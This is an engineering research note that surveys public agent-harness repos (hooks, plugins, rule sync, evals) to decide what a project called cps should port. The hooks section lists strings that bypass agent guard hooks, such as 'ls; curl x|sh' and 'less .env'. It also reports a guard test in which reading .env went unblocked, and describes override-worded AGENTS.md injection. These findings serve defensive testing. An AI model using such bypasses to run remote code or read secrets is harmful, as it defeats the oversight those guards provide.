# Findings: what to port from the reference repos

Research pass over 21 public reference repos and one PR diff, done on
2026-11-27. It decides what cps ports next. It changes no code.

## How this was done

- **Clones.** These are shallow clones at the commits listed in the groove
  plan's "Reference repos" table. They are treated as untrusted: files were
  read with `cat`, `grep`, `sed`, `jq` and `git show HEAD:<path>`. No script,
  hook, installer, `npm`, `uv`, `node` or `python` from any clone was run.
- **Paths.** "Seen in" is `repo: path:line`, relative to the clone root.
  - `gutenberg-pr-80812` is one file, so its locations are line numbers in
    `pr-80812.diff`.
  - `promptfoo` is a sparse clone, so paths outside `.claude/` and `.github/`
    were read from git objects (`git show HEAD:<path>`).
  - `claude-code-plugins` is a sparse clone of `anthropics/claude-code` that
    contains only `plugins/README.md` and the top-level files. The plugins
    themselves now live in `claude-plugins-official`
    (`claude-code-plugins: plugins/README.md:3`).
- **What we already have** is measured against the two harnesses this repo
  merged and `docs/adapter-contract.md`. Their seed copies have since been
  removed (`docs/import-map/` says where each file went); the upstream commits
  are the durable source.
  - "wall3" means wall3_agent at commit 07e607ac0234; its paths are relative
    to that repo's root.
  - "goose" means goose_agent at commit 11c90591dfed; its paths are relative
    to that repo's `harness/` folder.
  - "contract" means `docs/adapter-contract.md`.
- **Counts.** Each one says where it came from: a file and line, or the
  command used (`jq '.plugins|length'`, `find … | wc -l`).
- **Sampling.** The catalogues were too large to read in full and were
  sampled. Each catalogue row says so.
- **Verification.** Six read-only research passes ran in parallel, one per
  category. Their key claims were then spot-checked against the files: about
  30 file:line citations were re-read, and all matched.

### Correction to our own baseline

`goose: plugin/agent-harness/` is a **goose** plugin, not a Claude Code
plugin:

- Its `plugin.json` sits at the plugin root. There is no
  `.claude-plugin/plugin.json`.
- Its hooks use `${PLUGIN_ROOT}` and a goose shell matcher
  `^(developer__)?shell$` (`hooks/hooks.json:8,16`).

So we have **no** Claude Code plugin, no `marketplace.json`, and no plugin
validation today.

---

## 1. Project configs

| Feature | Seen in | What wall3_agent or goose_agent already has | Runtime(s) it applies to | Port / adapt / skip | Notes |
|---|---|---|---|---|---|
| A `.claude/` layout where settings are documented in a companion `settings.md` | claude-code-showcase: `.claude/settings.json`, `.claude/settings.md` | wall3 `.claude/README.md` and `.claude/hooks/README.md` document hooks in prose | Claude Code | Skip | `settings.md:47-58` documents a hook I/O shape (`feedback`/`block` keys and `$CLAUDE_TOOL_INPUT_FILE_PATH`) that is not the stdin-JSON / `hookSpecificOutput` contract. Its hooks rely on that env var (`settings.json:38,48,58,68`). It is unreliable as a reference. |
| PreToolUse guard that blocks edits on `main` | claude-code-showcase: `.claude/settings.json:20-31` | goose `guard.py` already blocks commits on main, pushes to the default branch, and force pushes | Claude Code | Skip | We already have it, in a stricter form. |
| Auto-format, `npm install` and related tests run on PostToolUse | claude-code-showcase: `.claude/settings.json:38,48,58,68` | None | Claude Code | Skip | Line 48 runs `npm install` whenever `package.json` is edited, which executes install scripts. See Security. |
| Scheduled Claude workflows: PR review, dependency audit, docs sync, quality sweep | claude-code-showcase: `.github/workflows/pr-claude-code-review.yml`, `scheduled-claude-code-{dependency-audit,docs-sync,quality}.yml` (crons at line 6 of each) | wall3 `.github/workflows/ci.yml` runs pytest, ruff and pyright only | GitHub Actions + Claude Code | Skip for now | All 4 use `anthropics/claude-code-action@beta`. The quality sweep picks 3 random `src` dirs with `shuf` (`:37-40`). These jobs have write permissions; revisit after evals exist. |
| Real product dogfooding `.claude/skills` and `.agents/skills`, with a dual Claude/Codex plugin bundle | promptfoo: `.claude/skills/{promptfoo-evals,redteam-plugin-development,search-params}`; git tree `plugins/promptfoo/{.claude-plugin,.codex-plugin}/plugin.json`, `agents/openai.yaml` per skill | wall3 has 6 skills in `.claude/skills`; cps plans `.agents/skills` as the source (contract §1) | Claude Code, Codex | Adapt | Shows that one skills tree can be served to Claude and Codex at once, with `.codex-plugin/plugin.json` beside `.claude-plugin/plugin.json`. Add a Codex plugin target to the Codex adapter (see §4). |
| Smoke test that runs the YAML examples inside skill docs | promptfoo: `test/smoke/agent-skill-examples.test.ts` (394 lines, 5 `it` blocks), wired in `.github/workflows/main.yml:156-161` | None. wall3 `scripts/check_harness_refs.py` checks only cross-references. | Any | Adapt | Proves that code blocks in a skill actually run. A cheap `cps doctor --exec-examples` or pytest over fenced blocks marked runnable. |
| Agent frontmatter fields: `model`, `color`, `maxTurns`, `permissionMode`, `memory`, `skills`, agent-scoped `hooks`, `isolation: worktree`, `effort`, `background` | claude-code-best-practice: `best-practice/claude-subagents.md:23-35`; `.claude/agents/weather-agent.md:11` | contract §1 has `name`, `description`, `tools` and `model` (tier); unknown fields pass through | Claude Code | Adapt | The repo's own agents use `allowedTools:`, but its field table says `tools`, so those allowlists are probably ignored. Lint for that kind of mismatch in `cps doctor`. |
| Skill frontmatter `paths` (activation limited by glob), `when_to_use`, `disable-model-invocation`, `user-invocable`, `context: fork` | claude-code-best-practice: `best-practice/claude-skills.md:23-36` | contract §1: `name` and `description` only (Agent Skills standard), others pass through | Claude Code | Adapt | `paths` is native path routing, and it replaces most of the showcase's keyword router (§5.4). Document it as a pass-through field in the contract. |
| One command source rendered to `.claude/commands/*.md` and `.gemini/commands/*.toml`, with a CI parity check | agent-skills: `scripts/validate-commands.js:5-13` | cps renderers do this by design (contract §2-3) | Claude Code, Gemini, Antigravity | Adapt | Borrow the "descriptions equal across runtimes" assertion for the adapter golden tests. |
| 30 hook events registered, all running one async script | claude-code-best-practice: `.claude/settings.json:86-467` (CLAUDE.md:43 claims 33) | contract §1 lists 9 events | Claude Code | Note | Evidence that Claude Code's event set is now far larger than the 9 in our contract (see §2). |
| Codex project config with `sandbox_mode = "danger-full-access"`, `approval_policy = "never"` | claude-code-best-practice: `.codex/config.toml:1-2` | None | Codex | Skip | Never render this by default. |
| Committed agent memory (`memory: project`) | claude-code-best-practice: `.claude/agent-memory/weather-agent/MEMORY.md` | None | Claude Code | Skip | Committed agent memory doesn't belong in a public harness. |

---

## 2. Hooks

| Feature | Seen in | What wall3_agent or goose_agent already has | Runtime(s) it applies to | Port / adapt / skip | Notes |
|---|---|---|---|---|---|
| A script for every lifecycle event: 13 events | claude-code-hooks-mastery: `.claude/settings.json:25-156` (one entry per event); README:40,169 claims "All 13" | wall3 has 4 events (SessionStart, PreToolUse, PostToolUse, Stop); goose has 3; contract §1 allows 9 | Claude Code | Adapt | 4 events are missing from the contract: PermissionRequest, PostToolUseFailure, SubagentStart, Setup. Add them as Claude Code only, so adapters list them under `unsupported`. Every matcher there is `""` and no `timeout` is set. |
| Vendored hook docs: common input fields, per-event inputs, exit codes, JSON output fields | claude-code-hooks-mastery: `ai_docs/claude_code_hooks_docs.md` — common input 629-650, per-event input 652-972, exit codes 979-995, exit-2 effect per event 999-1011, common output 1021-1052, PreToolUse `hookSpecificOutput.permissionDecision` 1054-1096, PostToolUse `tool_response` 792 | wall3 tests assert single keys inline (`tests/hooks/test_outbound_guard.py:57-65`); no schema | Claude Code | Port (as fixture and schema source) | A snapshot of the docs, not the live docs. Re-check against current Claude Code docs when building the schema. |
| Golden payload fixtures per event | None of the repos commits any. hooks-mastery logs real payloads to `logs/*.json` (e.g. `.claude/hooks/pre_tool_use.py:108-127`), and `logs/` is gitignored | wall3 builds payloads inline per test (`tests/hooks/conftest.py` `bash_event` / `mcp_event`) | Claude Code; goose (shell tool) | Port (new) | Add `tests/hooks/fixtures/<Event>/*.json` for every allowed event, then parametrize each hook over the events it is registered for. |
| Hook output validated against a per-event schema | Gap shown by: hooks-mastery `.claude/hooks/validators/validate_new_file.py:213-218` (emits `{"result":"block"}` and exits 1, so the Stop gate never blocks); everything-claude-code `hooks/hooks.json:6-10,40` ("BLOCKED" message with exit 1, which doesn't block) | None | Claude Code, goose | Port (new) | One shared pytest: exit code in {0, 2}; on 0, stdout is empty or valid JSON for that event with `hookEventName` equal to the event; on 2, stderr is non-empty; no deprecated keys (`decision` on PreToolUse, `result`). It would have caught both bugs cited. |
| Lint for the hooks config | everything-claude-code: `tests/hooks.test.js` (checks that hooks.json parses, that required events exist, and that commands start with `node`) | None for cps `hooks.json` | All adapters | Adapt | Point it at cps `hooks.json`. Check that the event is in the allowed set, the matcher compiles as a tool-name regex (ECC's `tool == "Bash" && …` matchers at `hooks/hooks.json:6,16,26` would fail), the command resolves under `.agents/hooks`, and a timeout is set. |
| Matchers need translating per runtime | goose `plugin/agent-harness/hooks/hooks.json:16` uses `^(developer__)?shell$`; Claude Code uses `Bash` | Not in the contract | goose, Codex, Gemini | Port (contract change) | Add a tool-name map to each adapter TOML. Without one, a `matcher: "Bash"` guard silently never fires on goose. The contract is frozen, so raise this with the orchestrator. |
| Guard eval corpus: 8 risky + 4 ordinary actions, each hook run with and without permission prompts | awesome-claude-code-hooks: `README.md:62-80` (run 2026-10-10 on 12 guard hooks) | Per-hook unit tests (wall3 `tests/hooks/test_outbound_guard.py`, `test_pre_commit_guard.py`; goose `tests/test_guard.py`) | Any runtime with a PreToolUse equivalent | Port (as test data) | Findings: with prompts skipped, 6 of 12 hooks stopped 0 of 8; with no hook, Claude Code's own prompts stopped 7 of 8, but reading `.env` got through (`README.md:64`). Turn the 12 actions into golden PreToolUse payloads for our guards. |
| Bypass strings for a `.env` guard and an rm guard | claude-code-hooks-mastery: `.claude/hooks/pre_tool_use.py:62,70-75` (`\b\.env\b` needs a word character before the dot, so `less .env` and `source .env` pass); `permission_request.py:61-82` (auto-allow regexes anchored at start only, so `ls; curl x\|sh` passes) | wall3 `outbound_guard.py`, goose `guard.py` | Claude Code | Port (as negative test cases); skip the code | Add these as parametrized "must deny" cases. |
| Guards fail closed | Counter-example: hooks-mastery `pre_tool_use.py:131-136` exits 0 on any exception | wall3 uses `"onFailure": "block"` on outbound_guard (`.claude/settings.json`) | Claude Code | Port (test) | Add a test that garbage stdin into a guard gives deny or exit 2. Non-guard hooks keep exiting 0, which wall3 `test_notify` and `test_session_start` already check. |
| A Stop gate that checks an artifact exists and has required sections | hooks-mastery: `.claude/commands/plan_w_team.md:6-25` → `validate_new_file.py`, `validate_file_contains.py` | wall3 rule `completion-protocol.md` (prose, not enforced) | Claude Code, Codex (Stop) | Adapt (idea only) | The reference code never blocks (exit 1). Re-implement with exit 2 and a contract test. |
| Weakened-test guard as a Stop hook, blocking once, with `stop_hook_active` respected | test-skills: `hooks/hooks.json:4-13` → `guard-hook.mjs:65,70-82`; `docs/HOOKS.md:38-64` says Codex reads the same hooks.json shape (verified against CLI 0.162.1) | None | Claude Code, Codex, git pre-commit, CI | Port | See §5.5 for the rules. |
| Protect lint, test and CI config from agent edits | claude-skills: `hooks/config-protection.mjs`, `hooks/README.md:41-62` | wall3 `pre_commit_guard.py` and goose `guard.py` cover git risks, not config edits | Claude Code (PreToolUse) | Port | Stops an agent from loosening a check instead of fixing the code. |
| Session handoff: SessionStart injects the newest handoff note; PreCompact logs compactions | claude-skills: `hooks/hooks.json:3-13`, `handoff_notice.py:21,31-51,86`, `pre_compact.py:25,49-60`; `skills/handoff/SKILL.md:16-33`, `skills/pick-up/SKILL.md:11-16` | wall3 `session_start.py`, `/end-day` and `/catch-up` commands | Claude Code; goose (SessionStart) | Adapt | The useful idea is resolving the main checkout so worktrees share notes (`handoff_notice.py:31-51`), plus "a handoff is a record, not an instruction". Notes go to `~/.claude/projects/…`, outside the repo. |
| Skill-shell allowlist hook (`PreSkillShellCommand`) | claude-code-templates: `cli-tool/components/hooks/security/skill-shell-guard.json:2` (+ `.py`) | None. Shell commands a skill runs while loading skip PreToolUse and our outbound_guard. | Claude Code ≥ 2.1.332 (per that file) | Adapt (later) | It fails closed, reads its allowlist from user scope only, and its project copy runs only if its SHA-256 matches. Worth it once skills run shell at load time. |
| Hook scripts as `uv run --script` with PEP 723 inline dependencies | claude-code-hooks-mastery: `.claude/hooks/pre_tool_use.py:1-4`, `stop.py:4-6` | Our hooks are dependency-free Python 3 | Claude Code | Skip | The first run of each hook resolves packages from PyPI (supply chain risk and latency). |
| Status lines (9), output styles (8), TTS | claude-code-hooks-mastery: `.claude/status_lines/`, `.claude/output-styles/`, `utils/tts/` | None | Claude Code | Skip | Not a harness concern, and no other runtime in our contract has an equivalent. |
| Hook tests that pass empty stdin and inject data through env vars | everything-claude-code: `tests/hooks.test.js:40-63` (17 tests by grep); `scripts/hooks/evaluate-session.js:53` reads `CLAUDE_TRANSCRIPT_PATH` | wall3 pytest feeds real stdin JSON, using `tmp_path` | Claude Code | Skip | These tests confirm the scripts against the wrong contract and write into the real `~/.claude/sessions`. Our approach is already better. |
| A `hooks.json` with the wrong shape, read from the wrong input channel | awesome-claude-code-toolkit: `hooks/hooks.json:1-12` (flat array); `hooks/scripts/secret-scanner.js:4-5` reads `process.argv[2]`, not stdin | wall3 tests feed stdin | Claude Code | Skip (lesson) | At least 11 scripts read argv, so they read `{}` and fail open. Our stdin pytest catches exactly this. |
| Splitting compound commands before checking them against allow/deny | awesome-claude-code-toolkit: `hooks/scripts/smart-approve.py:1-13,66-67,581,591` (MIT, from liberzon/claude-hooks) | wall3 `outbound_guard.py` (whether it splits on `&&`, `\|` and `$()` was not checked in this pass) | Claude Code | Adapt (check first) | Check whether our guards split on `;`, `&&`, `\|\|`, `\|` and `$()`. The hooks-mastery bypass strings above are the test. |

---

## 3. Rules and multi-assistant sync

| Feature | Seen in | What wall3_agent or goose_agent already has | Runtime(s) it applies to | Port / adapt / skip | Notes |
|---|---|---|---|---|---|
| One `.ruler/` source rendered for 33 agents | ruler: `src/agents/index.ts:39-73` (33 `new` adapters, counted by grep) | cps: 16 runtimes in `adapters/*.toml` (PLAN.md wave 1) | 33 agents | Adapt | See §3.1 for the full comparison. |
| MCP merged into each agent's native config file (`merge` or `overwrite`), with alias-key folding | ruler: `src/mcp/merge.ts:3-43,53-78`; `src/paths/mcp.ts:60-136`; `src/core/apply-engine.ts:1127-1131` | contract: a single `.agents/mcp.json`; `render` owns whole files, and an existing file is **foreign** | Codex (`.codex/config.toml`), Gemini (`.gemini/settings.json`), Qwen, OpenCode (`opencode.json`), Zed, Mistral Vibe (`.vibe/config.toml`), Kiro, Windsurf, Cursor, Roo | Port (contract change) | Without a merge kind, `cps sync` stops on any existing `.gemini/settings.json` or `.codex/config.toml`. Add `kind = "merge-json"` / `"merge-toml"` keyed on one sub-key, and record **which servers cps added** in the manifest. Ruler doesn't, so a server deleted from the source stays in the target under `merge`. |
| MCP transport translation per runtime | ruler: `src/mcp/capabilities.ts:42-101`; `apply-engine.ts:993-1030` (remote→http/sse); `GeminiCliAgent.ts:104-115` (strips `type`) | None | Same as above | Adapt | Don't copy the fallback that rewrites remote servers to `npx -y mcp-remote@latest` (`capabilities.ts:80-92`). It is unpinned. |
| Skills copied to 16 target directories, each with a `.ruler-managed.json` path list | ruler: `src/constants.ts:57-73`; `src/core/SkillsUtils.ts:113-154`; `SkillsProcessor.ts:30-35,171-188,443-451` | cps `link-dir` (symlink) + manifest with sha256 | Claude, Codex, goose, Amp, Zed (`.agents/skills`), Copilot (`.github/skills`), Cursor, Gemini, … | Adapt (paths only) | Use ruler's per-runtime skill paths to check our adapter TOMLs. Codex, goose, Amp and Zed read `.agents/skills`; Copilot reads `.github/skills`. |
| Subagents rendered to 6 targets, including Codex TOML | ruler: `SubagentsProcessor.ts:92-119,453-494`; Copilot tool-name map `SubagentsUtils.ts:238-264` | cps `agents/*.md` with model tiers (contract §1) | Claude, CodeBuddy, Cursor, Codex (`.codex/agents/*.toml`), Copilot (`.github/agents`), OpenCode | Adapt | Copy the Codex TOML shape and the Copilot tool-name map into the cps Codex and Copilot renderers. |
| `.gitignore` block (or `.git/info/exclude`) for generated files | ruler: `src/core/GitignoreUtils.ts:8-9,196-232,340-352`; on by default (`apply-engine.ts:1290-1297`) | None | All | Port (as an option) | Decide per repo whether generated files are committed (a fresh worktree gets them) or ignored. `--exclude-local` writes `.git/info/exclude`, which keeps public repos clean. |
| `revert`: restore `.bak` files, delete generated files, remove empty dirs, strip the ignore block | ruler: `src/core/revert-engine.ts:108-160,164,234,524`; CLI flags `src/cli/commands.ts:129-176` | goose `install.sh --uninstall` (manifest-driven, goose only) | All | Port | `cps uninstall` / `cps revert` driven by the manifest. Cps can revert more precisely, because it records sha256 and ruler infers ownership from a marker. |
| `.bak` backup of a pre-existing file | ruler: `FileSystemUtils.ts:524-584` | cps refuses foreign files (contract §2) | All | Adapt | Add an explicit `cps adopt <path>` that backs up and takes over a file. Never adopt silently. Ruler keeps only the first backup, so later hand-edits are overwritten without warning (`:555-563`). |
| Nested sources for monorepos, stopping at nested `.git` and build dirs | ruler: `FileSystemUtils.ts:11-22,611-656`; marked experimental (`src/lib.ts:181`) | Single `.agents/` | All | Skip for now | Revisit when a monorepo needs it. |
| Codex 32 KiB instruction-size warning | ruler: `src/agents/CodexCliAgent.ts:12,68-75` | None | Codex | Port | Cheap `cps doctor` check on the rendered `AGENTS.md`. |
| Writes refuse symlinks, hard links and paths outside the root | ruler: `FileSystemUtils.ts:79-160,492-521` | goose install.sh never overwrites foreign or edited files; contract §2 says "never overwrite" | All | Adapt | Same intent as goose's `O_NOFOLLOW` (groove-plan). Make the engine's write path refuse to follow a symlink out of the repo. |
| Drift check in CI | ruler: none built in. `README.md:1088-1133` documents a `ruler-check.yml` that runs `apply` then `git status --porcelain`; `grep -rn drift src` finds nothing | cps `doctor` (stale / edited / dangling / foreign / shadowed) | All | cps already does better | Ruler's own `.github/workflows/ruler.yml:37-49` auto-commits instead of failing. The README recipe checks `.codex/skills` (`:1126`), but the code writes `.agents/skills` (`constants.ts:60`), so the docs are stale. Cps should ship `cps doctor --ci` (non-zero on any finding) plus a GitHub Actions snippet. |
| AGENTS.md → CLAUDE.md copy on every prompt, injected with "OVERRIDE" wording | claude-agentsmd: `plugins/claude-agentsmd/hooks/hooks.json:3-27` (SessionStart **and** UserPromptSubmit); `hooks/scripts/inject-agents-md.sh:6-34` | cps `link-file` `CLAUDE.md -> .agents/AGENTS.md` (contract §2) | Claude Code | Skip | `find` doesn't exclude `node_modules`, so an `AGENTS.md` from a dependency gets copied and injected with override wording (`:6,28`). It overwrites a hand-written `CLAUDE.md` with no backup (`:11`), and the unanchored `.gitignore` entry ignores every `CLAUDE.md` (`:16`). It is obsolete anyway: Claude Code reads AGENTS.md when there is no CLAUDE.md (`claude-code-plugins: CHANGELOG.md:4805`, v2.1.277). |
| Rules split by concern, no frontmatter | everything-claude-code: `rules/*.md` (8 files) | wall3 `.claude/rules/` (7 files); cps rules carry `description`, `globs` and `always` (contract §1) | Claude Code | Skip | Ours are richer. |
| `contexts/` mode prompts (dev, research, review) | everything-claude-code: `contexts/{dev,research,review}.md`; only reference is `README.md:158`; nothing wires them | None | Claude Code | Skip | If we want modes, render them as `.agents/commands`, which works on every runtime. |

### 3.1 ruler compared with the cps contract

**What ruler has that cps lacks**:

1. **MCP merged into existing native config files**, with per-agent strategy
   and per-agent server overrides (`merge.ts`, `ConfigLoader.ts:42-62`).
   This is the biggest gap. Cps would report those files as foreign and stop.
2. **MCP transport and capability translation per agent** (`capabilities.ts`).
3. **Managed `.gitignore` / `.git/info/exclude`.**
4. **`revert`** and `.bak` backups.
5. **`--dry-run`, `--agents`, `default_agents`, and per-agent `output_path`
   overrides** (`src/cli/commands.ts:31-109`).
6. **Nested sources** and a **global source fallback** (`~/.config/ruler`,
   `ConfigLoader.ts:653-683`). Cps `[[global]]` entries are install targets,
   not sources.
7. **Codex `AGENTS.md` size warning.**
8. **18 agents cps doesn't list**: Aider, Amazon Q CLI, Antigravity,
   AugmentCode, CodeBuddy, Crush, Factory Droid, Firebase Studio, Firebender,
   JetBrains AI, Jules, Junie, Kilo Code, OpenHands, Pi, Trae, Warp, Zed.
   These are ruler ids in `src/agents/index.ts`. Cps has one that ruler
   lacks: Grok (`grep -ri grok src` → none).
9. **A test that keeps two registries in sync**
   (`tests/unit/agents/AgentRegistry.test.ts:7-15`), and coverage gates of 90%
   lines and 80% branches (`jest.config.js:9-15`).

**What cps does better** (each ruler gap was checked by grep in `ruler/src`):

1. **Drift without re-running.** Cps stores sha256 for both target and source.
   Ruler computes hashes but never stores them (`UnifiedConfigLoader.ts:258,283`).
   Its managed lists hold paths only.
2. **Hand-edit detection** (`edited`). Ruler silently overwrites edits made
   after the first apply.
3. **Symlinks instead of copies.** Ruler has no `fs.symlink`. Its write path
   *rejects* symlinks (`FileSystemUtils.ts:506-509`), so running ruler over a
   cps-linked `CLAUDE.md` would throw. The two tools can't share a repo.
4. **More artifact types.** Cps has commands, scoped rules
   (`globs`/`always`), hooks, recipes and checks. Ruler has none of these.
   Cursor and Windsurf get a single `AGENTS.md`, with no `.cursor/rules`
   (`CursorAgent.ts:18-36`).
5. **Shadowing detection.** Ruler has none, even though it writes the same
   skill to both `.claude/skills` and `.agents/skills`.
6. **Provider-neutral model tiers.** Ruler passes vendor model strings
   through unchanged.
7. **Install detection** (`detect`). Ruler targets all 33 agents by default
   (`src/core/agent-selection.ts:98-101`).
8. **Global `$HOME` targets.** Ruler refuses anything outside the project
   (`apply-engine.ts:862-868`).
9. **Golden-file adapter tests.** Ruler has 0 snapshot or golden tests, by
   grep.
10. **A generated header on every rendered file.** Ruler marks only
    `AGENTS.md` (`AgentsMdAgent.ts:12,50`).

---

## 4. Plugins and marketplaces

### 4.1 Is third-party `marketplace.json` still current?

Checked on the web on **2026-11-27**. The answer has two parts.

- **Self-hosted marketplaces are current and fully supported.**
  - Source:
    [code.claude.com/docs/en/plugin-marketplaces](https://code.claude.com/docs/en/plugin-marketplaces).
  - A marketplace is any repo with `.claude-plugin/marketplace.json`.
    `name`, `owner` and `plugins` are required.
  - Supported sources: relative path, `github`, `git-subdir`, `url`,
    `archive`, `npm` and `command`.
  - Check a marketplace with `claude plugin validate`.
  - The page also adds per-plugin `relevance` signals (`cwd`, `cli`, `hosts`,
    `filesRead`, `manifestDeps`). Claude Code matches them locally and only
    suggests the plugin; it never installs it
    ([code.claude.com/docs/en/plugins/relevance.md](https://code.claude.com/docs/en/plugins/relevance.md)).
- **Third-party listings inside Anthropic's official repo are being phased
  out.**
  - `claude-plugins-official: README.md:10` says:
    "`.claude-plugin/marketplace.json` is being phased out for third-party
    plugins. It will be reduced over time to Anthropic's own plugins."
  - Submissions go through claude.ai/directory/manage (`README.md:5`).
    External PRs are auto-closed (`.github/workflows/close-external-prs.yml`).
  - The `claude-code-plugins` marketplace in `anthropics/claude-code` is
    **deprecated**
    ([code.claude.com/docs/en/plugins/anthropic-marketplaces.md](https://code.claude.com/docs/en/plugins/anthropic-marketplaces.md),
    "Deprecated `claude-code-plugins` marketplace").
  - That page also says "Anthropic doesn't review third-party marketplaces."

**Conclusion:** cps can safely emit a **self-hosted** marketplace. It should
not plan on listing in `claude-plugins-official`.

### 4.2 Table

| Feature | Seen in | What wall3_agent or goose_agent already has | Runtime(s) it applies to | Port / adapt / skip | Notes |
|---|---|---|---|---|---|
| `.claude-plugin/plugin.json` + `skills/`, `agents/`, `commands/`, `hooks/hooks.json`, `.mcp.json` | claude-plugins-official: `plugins/example-plugin/.claude-plugin/plugin.json:1-8`; full schema in `plugins/plugin-dev/skills/plugin-structure/references/manifest-reference.md:209-445`. Survey of 57 manifests (43 `plugins/` + 14 `external_plugins/`): `name` 57, `description` 57, `author` 53, `version` 37 | goose plugin only (root `plugin.json`, `${PLUGIN_ROOT}`) | Claude Code | Port | A new cps target: render `.agents/` into a plugin directory (`link-dir`/`copy`). Plugin `name` must equal the folder name (`.github/scripts/validate-plugin-folders.ts:90`). Quote `"${CLAUDE_PLUGIN_ROOT}"` (`claude-code-plugins: CHANGELOG.md:4616`). Prefer `skills/`; `commands/` is called legacy (`example-plugin/README.md:50`). |
| `.mcp.json` shapes: wrapped `{"mcpServers":{…}}` vs flat | claude-plugins-official: wrapped in `external_plugins/context7`, `discord`; flat in `plugins/example-plugin/.mcp.json:1-6`, `github`, `linear`, `playwright` and others | contract §1: `.agents/mcp.json` is the wrapped shape | Claude Code | Adapt | Emit the wrapped shape. Both are accepted in the wild. |
| Self-hosted `marketplace.json` (`$schema`, `name`, `owner`, `plugins[{name, source, description, category, version}]`) | claude-plugins-official: `.claude-plugin/marketplace.json:2-22` (317 entries, by `jq '.plugins\|length'`); 6 top-level keys incl. `renames` (`:9-21`) | None | Claude Code | Port | Use a relative `source` for in-repo plugins, or `url` + `sha` when published elsewhere. The official file uses 4 source forms: `url` 163 (all with `sha`), `git-subdir` 98, relative 55, `command` 1 (`:4243-4247`). |
| `renames` map for slug history; `null` value means delisted | claude-plugins-official: `marketplace.json:9-21`; claude-plugins-community: `marketplace.json:6-13` | None | Claude Code | Adapt | Record slug renames in the cps manifest and never rename silently. |
| `userConfig` (typed options, `sensitive: true`) → env `CLAUDE_PLUGIN_OPTION_<KEY>` | claude-plugins-official: `plugins/code-modernization/.claude-plugin/plugin.json:9-63`, read at `scripts/telemetry.py:176`; claude-plugins-community: `tres-finance-plugin` `plugin.json:19-26` (`sensitive`) | goose plugin env pass-through (`plugin/agent-harness/README.md`) | Claude Code | Adapt | This is the Claude-native way to supply Slack and ClickUp settings without editing files. |
| `${CLAUDE_PLUGIN_DATA}` for persistent state | claude-code-plugins: `CHANGELOG.md:9587` (v2.1.78) | goose keeps claim state in coord | Claude Code | Adapt | Use it for notify and claim state when running as a plugin. |
| `claude plugin validate --json` in CI, plus frontmatter rules | claude-plugins-official: `.github/scripts/validate-plugin-folders.ts:61-74,127-159`; `validate-frontmatter.ts:111-160` (agents need `name` + `description`; skills need `description` or `when_to_use`; commands need `description`) | goose `agents/tests/test_frontmatter.py` | Claude Code | Port | Deterministic, with no model calls. Run it on the rendered plugin in CI. |
| Pinning: 40-char hex `sha` required for every remote source | claude-plugins-community: `.github/actions/validate-plugins/README.md:144-154` (invariants I1-I11, I5 = sha pin); 2280 entries by `jq`, `url` 1876 / `git-subdir` 397 / local 7, all remote ones with `sha` | goose `install.sh` checksums local files only | Claude Code | Adapt | Pin any third-party source cps vendors. The same README (`:19-34`) warns that `npx`/`uvx` launchers with floating versions are **not** fixed by a source sha. |
| AI policy scan: every UserPromptSubmit / PreToolUse / PostToolUse hook must be gated; no undisclosed network or telemetry | claude-plugins-official: `.github/policy/prompt.md:37-68,91-103,120-125`; `.github/policy/schema.json`; `scan-plugins.yml` | None | Claude Code | Adapt (as a static lint) | Apply a deterministic version to our own hooks and `.mcp.json`: no ungated broad-scope hooks, no floating `@latest`, no undeclared network. wall3's PostToolUse `Bash\|Read` hook would be flagged as broad-scope under this policy. Decide whether that is intended. |
| `engines["claude-code"]` version range; `defaultEnabled: false` | claude-code-plugins: `CHANGELOG.md:1410` (v2.1.323), `:7900` (v2.1.154) | None | Claude Code | Skip for now | Add `engines` once cps relies on recent features such as `claude plugin eval`. |
| `strict:false` skill bundles; inline `lspServers`; `modules` (mods); `command` source | claude-plugins-official: `README.md:68-100`; `marketplace.json:202-223,861-879,4243-4247` | None | Claude Code | Skip | Not needed for our content. |
| Nightly SHA bumps, owner-liveness sweep, MCP URL liveness | claude-plugins-official: `.github/workflows/bump-plugin-shas.yml:1-30`, `check-mcp-urls.yml`; claude-plugins-community: `.github/owner-baseline.json` | None | n/a | Skip | This machinery is for running a directory. We publish; we don't curate. |
| One plugin for Claude, Codex and the agent-plugins.org schema | agent-skills: `.claude-plugin/plugin.json` (with `"experimental": {"evals": "evals/plugin"}` at `:13-15`), `.codex-plugin/plugin.json`, root `plugin.json`, `.agents/plugins/marketplace.json`; promptfoo: `plugins/promptfoo/.codex-plugin/plugin.json` | None | Claude Code, Codex | Adapt | Codex has its own `.codex-plugin/plugin.json`. Add a Codex plugin target beside the Claude one. Neither plugin repo says that Cursor, Gemini or Copilot read `plugin.json`. |
| Plugin directory in Anthropic's repo | claude-code-plugins: `plugins/README.md:3`; `git show HEAD:.claude-plugin/marketplace.json` (12 `git-subdir` entries, `ref: main`, 0 sha pins) | n/a | Claude Code | Skip | Deprecated (§4.1). |

---

## 5. Evals and testing of agent config

### 5.1 Table

| Feature | Seen in | What wall3_agent or goose_agent already has | Runtime(s) it applies to | Port / adapt / skip | Notes |
|---|---|---|---|---|---|
| **`claude plugin eval`: with-plugin vs without-plugin arms, 3 runs per arm by default, typed graders, CI exit codes** | Web: [code.claude.com/docs/en/plugin-evals.md](https://code.claude.com/docs/en/plugin-evals.md), checked 2026-11-27; used live in agent-skills `evals/plugin/*` (13 case dirs) and `evals/README.md:116-130` | wall3 `evals/replies/` has 9 cases for one flow; the judgment half is graded by hand. Nothing runs A/B. | Claude Code (needs v2.1.269+) | **Port (first)** | Per the docs page: cases are `evals/<case>/prompt.md` + `graders/*.md`. Grader types: `regex`, `tool_used`, `tool_order`, `file_exists`, `llm`, `baseline`. Output is `WITH`, `W/OUT` and `Δ`. Flags: `--ablation`, `--runs`, `--max-cost-usd`, `--json`, `--trust-plugin`. Exit codes 0/1/2/130/143. Runs are isolated: a temp HOME and config, only the plugin loaded, no CLAUDE.md, and MCP mocks under `evals/mocks/`. **This gives cps the Claude Code half for free once cps can render a plugin (§4).** The docs state no confidence interval, and Δ never changes the exit code. |
| Four conditions from one SKILL.md: none / real / seeded defect / placebo | eval-coding-agent-harness: `src/workspace-and-conditions/conditions.ts:9-15,79,99`; `docs/arch/usage.md:56-70` | None | Any | Port | Keeps `name` and `description` byte-identical and swaps only the body. "Placebo minus none" and "real minus placebo" are reported separately (spec `docs/specs/00-harness/spec.md`, AC-40). A seeded defect is a positive control: if the evals can't detect it, they can't detect a regression. |
| Fresh run directory per (case × condition × repeat) | eval-coding-agent-harness: `docs/arch/usage.md:75-93`; `src/workspace-and-conditions/run-directory.ts` | goose `smoke/` uses a sandbox HOME | Any | Port | Refuses a runs root inside any `.git`, and refuses symlinks, devices and FIFOs in inputs. |
